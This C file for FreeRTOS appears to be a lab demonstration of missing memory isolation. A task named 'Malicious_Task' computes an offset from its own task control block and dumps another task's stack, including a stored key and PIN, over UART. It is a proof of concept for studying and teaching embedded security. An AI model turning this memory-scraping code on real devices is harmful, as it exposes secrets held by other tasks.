#include "FreeRTOS.h"
#include "task.h"

#include "uart.h"

#define mainTASK_PRIORITY    ( tskIDLE_PRIORITY + 2 )

void victim_task(void *pvParameters);
void malicious_function(void *pvParameters);

int main(int argc, char **argv){

	(void) argc;
	(void) argv;

    UART_init();

	xTaskCreate(
		victim_task,
		"Victim_Task",
		configMINIMAL_STACK_SIZE,
		NULL,
		mainTASK_PRIORITY,
		NULL
	);

	xTaskCreate(
		malicious_function,
		"Malicious_Task",
		configMINIMAL_STACK_SIZE,
		NULL,
		mainTASK_PRIORITY - 1,
		NULL
	);

	vTaskStartScheduler();

    for( ; ; );
}

/* Task Functions */
void victim_task(void *pvParameters) {

	(void) pvParameters;
	
	char secret_key[16] = "Key_GROUP15!";
    volatile uint32_t admin_pin = 2526;
    volatile uint32_t dummy_work = 0;

    for(;;) {
		for(int i=0; i<16; i++){
			dummy_work ^= secret_key[i];
		}
		
		UART_printf("\n--- BEGIN TASK1 ---\n");
		UART_printf("DEBUG: %x dummy_work\n", dummy_work);
		UART_printf("DEBUG: %x admin_pin\n", admin_pin);
		UART_printf("DEBUG: %s secret_key\n", secret_key);
		UART_printf("\n--- END TASK1 ---\n");
		
		
		dummy_work += admin_pin;
        vTaskDelay(pdMS_TO_TICKS(500));
    }
}

void malicious_function(void *pvParameters) {
    (void) pvParameters;

	TaskHandle_t cur_TCB = xTaskGetCurrentTaskHandle();

    // 1. Jump backwards over our own stack and the victim's TCB.
    // Multiplying by 2 ensures we land firmly inside the victim's stack block.
    // Subtracting an extra 10 words accounts for the Victim TCB size.
    uint32_t jump_offset = (configMINIMAL_STACK_SIZE * 2) + 10;
    
    // 2. Set the starting pointer for the sweep
    uint32_t *victim_stack_area = (uint32_t *)cur_TCB - jump_offset;

    for (;;) {
        UART_printf("\n--- STACK DUMP ---\n");

        // Go through memory until the stack size limit
		for (uint32_t i = 0; i < (configMINIMAL_STACK_SIZE + 32); i++) {
            uint32_t memory_value = victim_stack_area[i];
            UART_printf("[0x%x] DATA : 0x%x\n", 
                        (unsigned int)&victim_stack_area[i], 
                        memory_value);
        }

        UART_printf("--- DUMP COMPLETE ---\n");
        
        vTaskDelay(pdMS_TO_TICKS(1500));
    }
}